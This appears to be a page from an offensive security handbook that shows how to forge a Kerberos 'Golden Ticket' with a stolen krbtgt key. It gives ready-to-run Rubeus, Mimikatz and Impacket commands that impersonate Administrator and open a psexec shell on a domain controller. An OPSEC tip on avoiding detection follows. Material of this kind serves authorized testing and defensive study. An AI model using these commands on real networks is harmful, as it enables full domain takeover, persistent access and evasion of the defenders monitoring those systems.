# Golden Ticket

Forge a TGT offline using the `krbtgt` account's NTLM hash or AES-256 key, granting arbitrary domain privileges (e.g., `Administrator` / Domain Admin / Enterprise Admin).

---

## Prerequisites
- `<DOMAIN_SID>` (`Get-DomainSID` or `lookupsid.py`)
- `krbtgt` AES-256 key (preferred for OPSEC) or NT hash (via [DCSync](../credentials/dumping.md#3-dcsync--ntdsdit)).

{% tabs %}
{% tab title="Windows (Rubeus / Mimikatz)" %}
```cmd
# Rubeus (with /ldap to pull accurate user/group metadata)
Rubeus.exe golden /aes256:<KRBTGT_AES256> /sid:<DOMAIN_SID> /ldap /user:Administrator /ptt
```
```text
# Mimikatz / SafetyKatz
kerberos::golden /user:Administrator /domain:<DOMAIN> /sid:<DOMAIN_SID> /aes256:<KRBTGT_AES256> /ptt
```
{% endtab %}
{% tab title="Linux (Impacket ticketer)" %}
```bash
impacket-ticketer -aesKey <KRBTGT_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec <DOMAIN>/Administrator@<DC> -k -no-pass
```
{% endtab %}
{% endtabs %}

{% hint style="warning" %}
**OPSEC:** Always prefer **`/aes256`** (`-aesKey`) over RC4 (`-nthash`), set realistic lifetimes (default 10h, not 10 years!), and target real existing users rather than fake usernames.
{% endhint %}

